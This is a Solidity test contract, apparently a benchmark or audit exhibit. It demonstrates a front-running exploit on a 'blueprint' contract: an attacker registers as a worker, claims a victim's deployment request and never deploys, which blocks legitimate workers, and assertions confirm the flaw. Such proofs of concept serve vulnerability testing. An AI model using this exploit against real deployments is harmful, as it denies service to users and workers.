// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L08_r1 is ExhibitHarness {
    function _mkReq(address user, bytes32 pid, string memory prop) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://srv.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        address worker2 = address(0x2222);
        address worker3 = address(0x3333);

        bytes32 pidA = keccak256("projA");
        bytes32 pidB = keccak256("projB");
        bytes32 reqA = _mkReq(victim, pidA, "propA");
        bytes32 reqB = _mkReq(victim, pidB, "propB");

        bytes memory claimA = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA);
        bytes memory claimB = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB);

        // Probe before: a legitimate worker claims request A successfully.
        vm.startPrank(worker2);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), claimA);
        vm.stopPrank();
        assertTrue(okBefore, "legit claim should succeed before attack");

        // Attacker registers worker metadata then claims request B and never deploys.
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");
        blueprint.submitDeploymentRequest(pidB, reqB);
        vm.stopPrank();

        // Probe after: a fresh legitimate worker can no longer claim request B.
        vm.startPrank(worker3);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), claimB);
        vm.stopPrank();
        assertFalse(okAfter, "legit claim should be blocked after attacker hijack");
    }
}
